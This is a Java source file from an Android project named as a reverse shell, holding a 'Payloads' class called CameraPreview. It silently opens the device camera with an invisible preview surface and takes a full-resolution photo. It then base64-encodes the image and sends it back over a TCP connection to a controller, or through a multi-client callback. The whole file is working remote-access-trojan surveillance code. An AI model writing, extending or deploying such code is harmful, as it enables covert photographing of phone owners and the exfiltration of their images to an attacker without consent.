package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.util.Log;

import android.util.Base64;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;

import java.util.List;


public class CameraPreview {
    private Camera camera;
    private Context context;
    private OutputStream out;
    private PhotoCallback callback;
    static String TAG = "cameraPreviewClass";

    /** [FIX] callback utilise par le mode multi-client pour envoyer l'image via frame JSON. */
    public interface PhotoCallback {
        void onPhoto(String base64Image);
    }

    public CameraPreview(Context context) {
        try {
            this.context = context;
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    /** Mode legacy (tcpConnection) : ecrit l'image base64 + END123 sur le flux fourni. */
    public void startUp(int cameraID, OutputStream outputStream) {
        this.callback = null;
        this.out = outputStream;
        startUpInternal(cameraID);
    }

    /** Mode multi-client : renvoie l'image base64 via callback, sans ecrire sur la socket. */
    public void startUpWithCallback(int cameraID, PhotoCallback callback) {
        this.callback = callback;
        this.out = null;
        startUpInternal(cameraID);
    }

    private void startUpInternal(int cameraID) {
        try {
            camera = Camera.open(cameraID);
        } catch (RuntimeException e) {
            e.printStackTrace();
            notifyFailure();
            return;
        }
        if (camera == null) {
            notifyFailure();
            return;
        }
        Camera.Parameters parameters = camera.getParameters();
        List<Camera.Size> allSizes = parameters.getSupportedPictureSizes();
        Camera.Size size = allSizes.get(0);
        for (int i = 0; i < allSizes.size(); i++) {
            if (allSizes.get(i).width > size.width)
                size = allSizes.get(i);
        }

        parameters.setPictureSize(size.width, size.height);
        camera.setParameters(parameters);
        try {
            camera.setPreviewTexture(new SurfaceTexture(0));
            camera.startPreview();
        } catch (Exception e) {
            e.printStackTrace();
        }
        camera.takePicture(null, null, new Camera.PictureCallback() {
            @Override
            public void onPictureTaken(byte[] data, Camera camera) {
                releaseCamera();
                sendPhoto(data);
            }
        });
    }

    private void notifyFailure() {
        if (callback != null) {
            callback.onPhoto(null);
            return;
        }
        if (out != null) {
            try {
                out.write("END123\n".getBytes("UTF-8"));
            } catch (IOException ex) {
                ex.printStackTrace();
            }
        }
    }

    private void sendPhoto(byte[] data) {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        Bitmap bitmap = BitmapFactory.decodeByteArray(data, 0, data.length);
        if (bitmap == null) {
            notifyFailure();
            return;
        }
        bitmap.compress(Bitmap.CompressFormat.JPEG, 80, bos);

        byte[] byteArr = bos.toByteArray();
        final String encodedImage = Base64.encodeToString(byteArr, Base64.DEFAULT);

        // [FIX] mode multi-client : envoi via callback (encapsule dans une frame par TcpClient)
        if (callback != null) {
            callback.onPhoto(encodedImage);
            return;
        }
        // mode legacy inchange
        Thread thread = new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    out.write(encodedImage.getBytes("UTF-8"));
                    out.write("END123\n".getBytes("UTF-8"));
                } catch (Exception e) {
                    Log.e(TAG, e.getMessage());
                }
            }
        });
        thread.start();
    }

    private void releaseCamera() {
        if (camera != null) {
            camera.stopPreview();
            camera.release();
            camera = null;
        }
    }
}
